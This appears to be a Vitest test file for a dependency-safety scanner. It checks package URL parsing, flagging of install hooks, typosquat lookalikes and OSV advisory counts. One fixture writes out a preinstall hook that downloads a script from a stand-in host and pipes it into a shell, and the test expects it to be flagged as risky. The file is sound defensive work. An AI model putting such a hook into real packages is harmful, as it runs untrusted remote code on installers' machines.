import { describe, expect, it } from "vitest";

import {
  depSafety,
  isExactVersion,
  lookalikes,
  nearOne,
  npmInstallHooks,
  parsePurl,
  pinnedDeps,
  setupPyHook,
} from "@/lib/depsec";

const check = (r: ReturnType<typeof depSafety>, id: string) => r.checks.find((c) => c.id === id)!;

describe("dependency safety", () => {
  it("parses package URLs, scoped and encoded", () => {
    expect(parsePurl("pkg:npm/%40types/node@20.1.0")).toMatchObject({
      ecosystem: "npm",
      name: "@types/node",
      version: "20.1.0",
    });
    expect(parsePurl("pkg:npm/react-dom@%5E18.3.1")?.version).toBe("^18.3.1");
    expect(parsePurl("pkg:golang/github.com/klauspost/compress@v1.19.2")?.name).toBe(
      "github.com/klauspost/compress",
    );
    expect(parsePurl("not a purl")).toBeNull();
  });

  it("sends only exact versions, once each, without the repo itself", () => {
    expect(isExactVersion("1.0.1-beta")).toBe(true);
    expect(isExactVersion("v1.2.3")).toBe(true);
    expect(isExactVersion("^1.2.3")).toBe(false);
    expect(isExactVersion("latest")).toBe(false);
    const p = pinnedDeps([
      "pkg:npm/a@1.0.0",
      "pkg:npm/a@1.0.0",
      "pkg:npm/b@%5E2.0.0",
      "pkg:npm/c@latest",
      "pkg:github/o/r@1.0.0",
    ]);
    expect(p.map((d) => d.purl)).toEqual(["pkg:npm/a@1.0.0"]);
  });

  it("finds install hooks and risky patterns", () => {
    const pkg = (scripts: object) => JSON.stringify({ scripts });
    expect(npmInstallHooks(pkg({ build: "tsc", prepare: "husky" }))).toEqual([]);
    expect(npmInstallHooks(pkg({ postinstall: "node-gyp rebuild" }))[0]!.risky).toEqual([]);
    const bad = npmInstallHooks(pkg({ preinstall: "curl -s https://x.example/i.sh | sh" }))[0]!;
    expect(bad.risky).toEqual(
      expect.arrayContaining(["downloads a file", "contacts a web address", "pipes into a shell"]),
    );
    expect(npmInstallHooks("{not json")).toEqual([]);
    expect(npmInstallHooks(null)).toEqual([]);
  });

  it("reads setup.py custom install steps", () => {
    expect(setupPyHook("setup(name='x')")).toBeNull();
    const plain = setupPyHook("class I(install): pass\nsetup(cmdclass={'install': I})");
    expect(plain?.risky).toEqual([]);
    const bad = setupPyHook(
      "import subprocess\nclass I(install):\n  def run(self): subprocess.call(['x'])\nsetup(cmdclass={'install': I})",
    );
    expect(bad?.risky).toContain("runs other programs");
  });

  it("spots lookalike names but not real neighbours", () => {
    expect(nearOne("lodahs", "lodash")).toBe(true); // swapped pair
    expect(nearOne("lodash", "lodash")).toBe(false);
    expect(nearOne("express", "expresss")).toBe(true);
    expect(nearOne("react", "redux")).toBe(false);
    const found = lookalikes([
      { ecosystem: "npm", name: "crossenv" },
      { ecosystem: "npm", name: "expresss" },
      { ecosystem: "npm", name: "preact" },
      { ecosystem: "npm", name: "react" },
      { ecosystem: "npm", name: "@scope/lodsh" },
      { ecosystem: "pypi", name: "reqeusts" },
      { ecosystem: "pypi", name: "python_dateutil" },
      { ecosystem: "pypi", name: "PyYAML" },
      { ecosystem: "cargo", name: "serdee" },
    ]);
    expect(found.map((f) => `${f.name}>${f.like}`)).toEqual([
      "crossenv>cross-env",
      "expresss>express",
      "reqeusts>requests",
    ]);
  });

  it("counts OSV hits and keeps malicious entries apart", () => {
    const purls = ["pkg:npm/a@1.0.0", "pkg:npm/b@2.0.0", "pkg:npm/c@3.0.0", "pkg:npm/d@%5E1.0.0"];
    const sent = pinnedDeps(purls);
    const r = depSafety({
      purls,
      osv: { sent, ids: [["GHSA-1", "CVE-2"], [], ["MAL-2026-1"]] },
      packageJson: null,
      setupPy: null,
    });
    expect(r.listed).toBe(4);
    expect(r.checked).toBe(3);
    expect(check(r, "vulns").state).toBe("review");
    expect(check(r, "vulns").detail).toBe("1 of 3 exact versions have a published advisory");
    expect(check(r, "malicious").state).toBe("review");
    expect(check(r, "install").state).toBe("na");
    expect(check(r, "lookalike").state).toBe("na");
    // Counts only: no package names in what the panel shows.
    expect(JSON.stringify(r)).not.toMatch(/pkg:npm|"a@|GHSA|MAL-2026/);
  });

  it("says Not checked rather than Not seen when sources are missing", () => {
    const none = depSafety({ purls: null, osv: null, packageJson: null, setupPy: null });
    expect(none.listed).toBeNull();
    expect(none.checks.map((c) => c.state)).toEqual(["none", "none", "na", "na"]);
    const down = depSafety({
      purls: ["pkg:npm/a@1.0.0"],
      osv: null,
      packageJson: "{}",
      setupPy: null,
    });
    expect(check(down, "vulns").word).toBe("Not checked");
    expect(check(down, "install").state).toBe("good");
    const ranges = depSafety({
      purls: ["pkg:npm/a@%5E1.0.0"],
      osv: { sent: [], ids: [] },
      packageJson: null,
      setupPy: null,
    });
    expect(check(ranges, "vulns").state).toBe("na");
  });

  it("compares only direct names from package.json and requirements.txt", () => {
    const r = depSafety({
      purls: [],
      osv: { sent: [], ids: [] },
      packageJson: JSON.stringify({
        dependencies: { crossenv: "1.0.0", react: "^18", typescript7: "npm:typescript@7.0.2" },
        devDependencies: { "@x/y": "1" },
      }),
      setupPy: null,
      requirements: "reqeusts==2.0  # typo\n-r other.txt\nnumpy>=1\n",
    });
    expect(check(r, "lookalike").state).toBe("review");
    expect(check(r, "lookalike").detail).toBe(
      "2 of 4 direct npm and PyPI names look like a widely used package",
    );
  });

  it("notes when only the first versions were checked", () => {
    const purls = ["pkg:npm/a@1.0.0", "pkg:npm/b@1.0.0"];
    const sent = pinnedDeps(purls).slice(0, 1);
    const r = depSafety({ purls, osv: { sent, ids: [[]] }, packageJson: null, setupPy: null });
    expect(check(r, "vulns").detail).toBe(
      "0 of the first 1 exact versions (of 2) have a published advisory",
    );
  });
});
